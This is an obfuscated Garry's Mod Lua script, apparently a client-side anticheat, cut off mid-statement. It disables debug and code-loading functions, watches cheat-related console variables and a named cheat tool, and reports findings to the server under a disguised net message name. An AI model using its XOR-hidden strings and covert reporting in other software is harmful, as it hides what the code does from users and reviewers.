do‪‪‪‪=elseif‪‪({[‪‪‪‪‪‪‪'77706d7b6c6a']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6a7f7c727b'][‪‪‪‪‪‪‪'77706d7b6c6a']})local ‪‪‪‪and=‪[‪‪‪‪‪‪‪'707b6a']local ‪‪‪‪‪‪‪‪function=elseif‪‪({[‪‪‪‪‪‪‪'4d6a7f6c6a']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'707b6a'][‪‪‪‪‪‪‪'4d6a7f6c6a'],[‪‪‪‪‪‪‪'496c776a7b4a7f7c727b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'707b6a'][‪‪‪‪‪‪‪'496c776a7b4a7f7c727b'],[‪‪‪‪‪‪‪'4c7b7f7a4d6a6c777079']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'707b6a'][‪‪‪‪‪‪‪'4c7b7f7a4d6a6c777079'],[‪‪‪‪‪‪‪'496c776a7b4d6a6c777079']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'707b6a'][‪‪‪‪‪‪‪'496c776a7b4d6a6c777079'],[‪‪‪‪‪‪‪'4d7b707a4a714d7b6c687b6c']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'707b6a'][‪‪‪‪‪‪‪'4d7b707a4a714d7b6c687b6c'],[‪‪‪‪‪‪‪'4c7b7d7b77687b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'707b6a'][‪‪‪‪‪‪‪'4c7b7d7b77687b'],[‪‪‪‪‪‪‪'4c7b7f7a4b57706a']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'707b6a'][‪‪‪‪‪‪‪'4c7b7f7a4b57706a'],[‪‪‪‪‪‪‪'496c776a7b4b57706a']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'707b6a'][‪‪‪‪‪‪‪'496c776a7b4b57706a'],[‪‪‪‪‪‪‪'4c7b7f7a5b706a776a67']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'707b6a'][‪‪‪‪‪‪‪'4c7b7f7a5b706a776a67'],[‪‪‪‪‪‪‪'496c776a7b4d6a6c7b7f73']=‪‪‪‪and[‪‪‪‪‪‪‪'496c776a7b4d6a6c7b7f73'],[‪‪‪‪‪‪‪'4c7b7f7a4d6a6c7b7f73']=‪‪‪‪and[‪‪‪‪‪‪‪'4c7b7f7a4d6a6c7b7f73']})local ‪‪‪in=elseif‪‪({[‪‪‪‪‪‪‪'797b6a77707871']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'7a7b7c6b79'][‪‪‪‪‪‪‪'797b6a77707871'],[‪‪‪‪‪‪‪'797b6a6b6e687f726b7b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'7a7b7c6b79'][‪‪‪‪‪‪‪'797b6a6b6e687f726b7b']})local ‪‪‪‪‪‪‪‪do=elseif‪‪({[‪‪‪‪‪‪‪'7a6b736e']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6d6a6c777079'][‪‪‪‪‪‪‪'7a6b736e'],[‪‪‪‪‪‪‪'7877707a']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6d6a6c777079'][‪‪‪‪‪‪‪'7877707a'],[‪‪‪‪‪‪‪'7271697b6c']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6d6a6c777079'][‪‪‪‪‪‪‪'7271697b6c'],[‪‪‪‪‪‪‪'5b666e72717a7b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6d6a6c777079'][‪‪‪‪‪‪‪'5b666e72717a7b'],[‪‪‪‪‪‪‪'78716c737f6a']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6d6a6c777079'][‪‪‪‪‪‪‪'78716c737f6a'],})local function‪‪‪‪‪‪‪‪‪‪‪=elseif‪‪({[‪‪‪‪‪‪‪'5d7f6e6a6b6c7b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6c7b707a7b6c'][‪‪‪‪‪‪‪'5d7f6e6a6b6c7b'],[‪‪‪‪‪‪‪'4d7b6a4c7b707a7b6c4a7f6c797b6a']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6c7b707a7b6c'][‪‪‪‪‪‪‪'4d7b6a4c7b707a7b6c4a7f6c797b6a'],[‪‪‪‪‪‪‪'4c7b7f7a4e77667b72']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6c7b707a7b6c'][‪‪‪‪‪‪‪'4c7b7f7a4e77667b72'],[‪‪‪‪‪‪‪'5d7f6e6a6b6c7b4e77667b726d']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6c7b707a7b6c'][‪‪‪‪‪‪‪'5d7f6e6a6b6c7b4e77667b726d']})local ‪‪‪‪‪‪‪and=elseif‪‪({[‪‪‪‪‪‪‪'597b6a4a7f7c727b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'7d71707d7173737f707a'][‪‪‪‪‪‪‪'597b6a4a7f7c727b']})local ‪‪‪‪‪end=elseif‪‪({[‪‪‪‪‪‪‪'597b6a4a7f7c727b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'76717175'][‪‪‪‪‪‪‪'597b6a4a7f7c727b'],[‪‪‪‪‪‪‪'5f7a7a']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'76717175'][‪‪‪‪‪‪‪'5f7a7a'],[‪‪‪‪‪‪‪'4c7b7371687b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'76717175'][‪‪‪‪‪‪‪'4c7b7371687b']})local while‪‪‪‪‪‪‪‪‪=elseif‪‪({[‪‪‪‪‪‪‪'4a7f7c727b4a71544d5150']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6b6a7772'][‪‪‪‪‪‪‪'4a7f7c727b4a71544d5150'],[‪‪‪‪‪‪‪'544d51504a714a7f7c727b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6b6a7772'][‪‪‪‪‪‪‪'544d51504a714a7f7c727b'],[‪‪‪‪‪‪‪'5c7f6d7b282a5b707d717a7b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6b6a7772'][‪‪‪‪‪‪‪'5c7f6d7b282a5b707d717a7b']})local end‪‪‪‪‪‪‪‪‪‪=elseif‪‪({[‪‪‪‪‪‪‪'4d565f2c2b28']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'767f6d76'][‪‪‪‪‪‪‪'4d565f2c2b28']})then‪‪[‪‪‪‪‪‪‪'6c7f696d7b6a'](‪[‪‪‪‪‪‪‪'4159'],‪‪‪‪‪‪‪'414d5d4c574e4a',‪‪‪‪‪‪‪'7d767b7b6d7b')then‪‪[‪‪‪‪‪‪‪'6c7f696d7b6a'](‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'7a7b7c6b79'],‪‪‪‪‪‪‪'6d7b6a72717d7f72',function ()end )then‪‪[‪‪‪‪‪‪‪'6c7f696d7b6a'](‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'7a7b7c6b79'],‪‪‪‪‪‪‪'797b6a72717d7f72',function ()end )then‪‪[‪‪‪‪‪‪‪'6c7f696d7b6a'](‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'7a7b7c6b79'],‪‪‪‪‪‪‪'6d7b6a6b6e687f726b7b',function ()end )then‪‪[‪‪‪‪‪‪‪'6c7f696d7b6a'](‪[‪‪‪‪‪‪‪'4159'],‪‪‪‪‪‪‪'4c6b704d6a6c7770795b66',function ()end )then‪‪[‪‪‪‪‪‪‪'6c7f696d7b6a'](‪[‪‪‪‪‪‪‪'4159'],‪‪‪‪‪‪‪'5d71736e77727b4d6a6c777079',function ()end )then‪‪[‪‪‪‪‪‪‪'6c7f696d7b6a'](‪[‪‪‪‪‪‪‪'4159'],‪‪‪‪‪‪‪'5d71736e77727b5877727b',function ()end )local and‪‪‪‪‪‪‪=function (‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪return)local false‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪=‪‪‪in[‪‪‪‪‪‪‪'797b6a77707871'](‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪return)return end‪‪‪‪‪‪‪‪‪‪[‪‪‪‪‪‪‪'4d565f2c2b28'](false‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪[‪‪‪‪‪‪‪'6d76716c6a416d6c7d']..false‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪[‪‪‪‪‪‪‪'6d716b6c7d7b']..false‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪[‪‪‪‪‪‪‪'69767f6a'])end local ‪‪‪‪do={‪‪‪‪‪‪‪'7d767b7f6a',‪‪‪‪‪‪‪'767f7d75',‪‪‪‪‪‪‪'7c676e7f6d6d',‪‪‪‪‪‪‪'70716d6e6c7b7f7a',‪‪‪‪‪‪‪'7f7773',‪‪‪‪‪‪‪'7b666e7271776a'}local ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪elseif=function (‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪elseif)‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪elseif=‪‪‪‪‪‪‪‪do[‪‪‪‪‪‪‪'7271697b6c'](‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪elseif)for repeat‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪in in then‪‪[‪‪‪‪‪‪‪'776e7f776c6d'](‪‪‪‪do)do if ‪‪‪‪‪‪‪‪do[‪‪‪‪‪‪‪'7877707a'](‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪elseif,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪in)then return true end end return false end local until‪‪‪‪‪‪‪‪‪‪‪‪‪={}local ‪false={}local ‪‪in=then‪‪[‪‪‪‪‪‪‪'6a716d6a6c777079']({})local true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪=function (else‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,false‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)do‪‪‪‪[‪‪‪‪‪‪‪'77706d7b6c6a'](until‪‪‪‪‪‪‪‪‪‪‪‪‪,{else‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,false‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪||‪‪‪‪‪‪‪''})end local in‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪=function (‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪true)do‪‪‪‪[‪‪‪‪‪‪‪'77706d7b6c6a'](‪false,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪true)end local ‪‪‪‪‪‪‪‪‪‪‪‪‪‪false=function ()for ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪return,goto‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪ in then‪‪[‪‪‪‪‪‪‪'776e7f776c6d'](‪false)do goto‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪()end if (#until‪‪‪‪‪‪‪‪‪‪‪‪‪>0)then ‪‪‪‪‪‪‪‪function[‪‪‪‪‪‪‪'4d6a7f6c6a'](‪‪‪‪‪‪‪'4d6a7b7f73304c7b697f6c7a')‪‪‪‪‪‪‪‪function[‪‪‪‪‪‪‪'496c776a7b4a7f7c727b'](until‪‪‪‪‪‪‪‪‪‪‪‪‪)‪‪‪‪‪‪‪‪function[‪‪‪‪‪‪‪'4d7b707a4a714d7b6c687b6c']()‪‪‪‪end[‪‪‪‪‪‪‪'4c7b7371687b'](‪‪in)end end ‪‪‪‪end[‪‪‪‪‪‪‪'4d77736e727b'](60,‪‪‪‪‪‪‪‪‪‪‪‪‪‪false)‪‪‪‪end[‪‪‪‪‪‪‪'5d6c7b7f6a7b'](‪‪in,300,0,‪‪‪‪‪‪‪‪‪‪‪‪‪‪false)local local‪‪‪‪‪‪‪‪‪‪‪={‪‪‪‪‪‪‪'7a7b7c6b79',‪‪‪‪‪‪‪'6c7b707a7b6c',‪‪‪‪‪‪‪'7d687f6c6d',‪‪‪‪‪‪‪'7d71707d7173737f707a',‪‪‪‪‪‪‪'6a77737b6c',‪‪‪‪‪‪‪'7877727b',‪‪‪‪‪‪‪'707b6a',‪‪‪‪‪‪‪'6a7f7c727b',‪‪‪‪‪‪‪'76717175',‪‪‪‪‪‪‪'74776a',‪‪‪‪‪‪‪'767f6d76'}local do‪‪‪‪‪‪={‪‪‪‪‪‪‪'597b6a5d7170487f6c',‪‪‪‪‪‪‪'597b6a5d7170487f6c506b737c7b6c',‪‪‪‪‪‪‪'597b6a5d7170487f6c4d6a6c777079',‪‪‪‪‪‪‪'4c6b705d71706d71727b5d7173737f707a',‪‪‪‪‪‪‪'6d7b6a787b7068',‪‪‪‪‪‪‪'797b6a787b7068',‪‪‪‪‪‪‪'6c7f696d7b6a',‪‪‪‪‪‪‪'4c6b704d6a6c777079',‪‪‪‪‪‪‪'4c6b704d6a6c7770795b66',‪‪‪‪‪‪‪'5d71736e77727b4d6a6c777079',‪‪‪‪‪‪‪'5d71736e77727b5877727b'}local ‪‪‪‪‪‪‪‪‪‪‪‪‪in={}local do‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪={}for until‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,‪‪‪‪‪‪‪‪‪‪‪‪‪‪for in then‪‪[‪‪‪‪‪‪‪'776e7f776c6d'](local‪‪‪‪‪‪‪‪‪‪‪)do ‪‪‪‪‪‪‪‪‪‪‪‪‪in[‪‪‪‪‪‪‪‪‪‪‪‪‪‪for]={}for true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪repeat in then‪‪[‪‪‪‪‪‪‪'6e7f776c6d'](then‪‪[‪‪‪‪‪‪‪'6c7f69797b6a'](‪[‪‪‪‪‪‪‪'4159'],‪‪‪‪‪‪‪‪‪‪‪‪‪‪for))do if then‪‪[‪‪‪‪‪‪‪'776d786b707d6a777170'](‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪repeat)then ‪‪‪‪‪‪‪‪‪‪‪‪‪in[‪‪‪‪‪‪‪‪‪‪‪‪‪‪for][true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪]=and‪‪‪‪‪‪‪(‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪repeat)end end end for ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪local,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪then in then‪‪[‪‪‪‪‪‪‪'776e7f776c6d'](do‪‪‪‪‪‪)do do‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪[‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪then]=and‪‪‪‪‪‪‪(then‪‪[‪‪‪‪‪‪‪'6c7f69797b6a'](‪[‪‪‪‪‪‪‪'4159'],‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪then))end in‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(function ()for ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪and,continue‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪ in then‪‪[‪‪‪‪‪‪‪'776e7f776c6d'](local‪‪‪‪‪‪‪‪‪‪‪)do for end‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪continue in then‪‪[‪‪‪‪‪‪‪'6e7f776c6d'](then‪‪[‪‪‪‪‪‪‪'6c7f69797b6a'](‪[‪‪‪‪‪‪‪'4159'],continue‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪))do if then‪‪[‪‪‪‪‪‪‪'776d786b707d6a777170'](‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪continue)and (‪‪‪‪‪‪‪‪‪‪‪‪‪in[continue‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪][end‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪]~=nil )and (and‪‪‪‪‪‪‪(‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪continue)~=‪‪‪‪‪‪‪‪‪‪‪‪‪in[continue‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪][end‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪])then true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(3,continue‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)break end end end end )in‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(function ()for ‪‪‪‪‪‪‪‪‪‪break,not‪‪‪ in then‪‪[‪‪‪‪‪‪‪'6e7f776c6d'](do‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)do if (and‪‪‪‪‪‪‪(then‪‪[‪‪‪‪‪‪‪'6c7f69797b6a'](‪[‪‪‪‪‪‪‪'4159'],‪‪‪‪‪‪‪‪‪‪break))~=not‪‪‪)then true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(3,not‪‪‪)break end end end )local break‪‪‪‪‪‪‪‪‪={{‪‪‪‪‪‪‪'6d68417f727271697d6d726b7f',4,0},{‪‪‪‪‪‪‪'6d68417d767b7f6a6d',5,0},{‪‪‪‪‪‪‪'76716d6a416a77737b6d7d7f727b',8,1},{‪‪‪‪‪‪‪'737f6a4169776c7b786c7f737b',9,0},{‪‪‪‪‪‪‪'737f6a41786b72727c6c7779766a',10,0}}in‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(function ()for ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪elseif,do‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪ in then‪‪[‪‪‪‪‪‪‪'776e7f776c6d'](break‪‪‪‪‪‪‪‪‪)do if (not then‪‪[‪‪‪‪‪‪‪'5d7170487f6c5b66776d6a6d'](do‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪[1]))or (then‪‪[‪‪‪‪‪‪‪'597b6a5d7170487f6c506b737c7b6c'](do‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪[1])~=do‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪[3])then true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(do‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪[2])return end end end )local local‪‪‪‪‪={‪‪‪‪‪‪‪'707f737b'}local local‪‪‪‪‪‪‪‪‪‪={‪‪‪‪‪‪‪'737f6a41786b72727c6c7779766a'}local ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪if=‪[‪‪‪‪‪‪‪'585d485f4c414d5b4c485b4c415d5f50415b465b5d4b4a5b']local do‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪=‪[‪‪‪‪‪‪‪'585d485f4c415d565b5f4a']in‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(function ()for ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪in,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪do in then‪‪[‪‪‪‪‪‪‪'776e7f776c6d'](local‪‪‪‪‪‪‪‪‪‪)do local ‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪return=then‪‪[‪‪‪‪‪‪‪'597b6a5d7170487f6c'](‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪do)[‪‪‪‪‪‪‪'597b6a58727f796d'](then‪‪[‪‪‪‪‪‪‪'597b6a5d7170487f6c'](‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪do))if ‪[‪‪‪‪‪‪‪'7c776a'][‪‪‪‪‪‪‪'7c7f707a'](‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪return,do‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)!=0 then continue end true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(27,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪do)end for local‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪,return‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪ in then‪‪[‪‪‪‪‪‪‪'776e7f776c6d'](local‪‪‪‪‪)do local ‪‪‪while=then‪‪[‪‪‪‪‪‪‪'597b6a5d7170487f6c'](return‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)[‪‪‪‪‪‪‪'597b6a58727f796d'](then‪‪[‪‪‪‪‪‪‪'597b6a5d7170487f6c'](return‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪))if ‪[‪‪‪‪‪‪‪'7c776a'][‪‪‪‪‪‪‪'7c7f707a'](‪‪‪while,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪if)!=0 then continue end true‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(28,return‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪)end end )local ‪‪‪‪‪‪‪‪‪‪else={{‪‪‪‪‪‪‪'4d737b79567f7d75414e7f70777d',22}}in‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪(function ()for continue‪‪‪‪‪‪‪‪,‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪in in then‪‪[‪‪‪‪‪‪‪'776e7f776c6d'](‪‪‪‪‪‪‪‪‪‪else)do if 